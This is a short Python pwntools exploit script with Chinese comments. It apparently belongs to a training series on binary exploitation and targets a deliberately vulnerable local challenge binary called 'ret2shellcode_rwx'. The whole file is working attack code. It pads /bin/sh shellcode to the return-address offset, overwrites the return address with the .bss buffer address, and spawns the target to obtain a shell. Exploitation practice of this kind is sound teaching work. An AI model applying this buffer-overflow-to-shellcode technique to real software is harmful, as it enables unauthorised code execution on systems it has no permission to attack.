#!/usr/bin/env python3
"""案例 2 ret2shellcode：程序没有 system，但把输入 strncpy 到 .bss 的 buf2。
该样本在旧链接器下数据段可执行（现在需要 tools/mkrwx.py 还原 RWX），
把 shellcode 放在 payload 开头，程序复制到 buf2 后返回，返回地址改成
buf2 即执行 shellcode。目标是 attachments/ret2shellcode_rwx。"""
import common
from pwn import asm, log, p32, shellcraft


def run():
    elf = common.load("ret2shellcode_rwx")
    buf2 = elf.symbols["buf2"]
    shellcode = asm(shellcraft.sh())
    log.info("buf2 = %#x，shellcode %d 字节", buf2, len(shellcode))
    if b"\n" in shellcode or b"\n" in p32(buf2):
        raise RuntimeError("shellcode 含换行，gets 会截断")

    payload = shellcode.ljust(common.RET_OFFSET, b"A") + p32(buf2)
    log.info("payload %d 字节：shellcode + 填充 + buf2 地址", len(payload))

    io = common.spawn("ret2shellcode_rwx")
    io.sendlineafter(b"this time !!!", payload)
    common.pwned(io, "ret2shellcode")


if __name__ == "__main__":
    common.run(run)
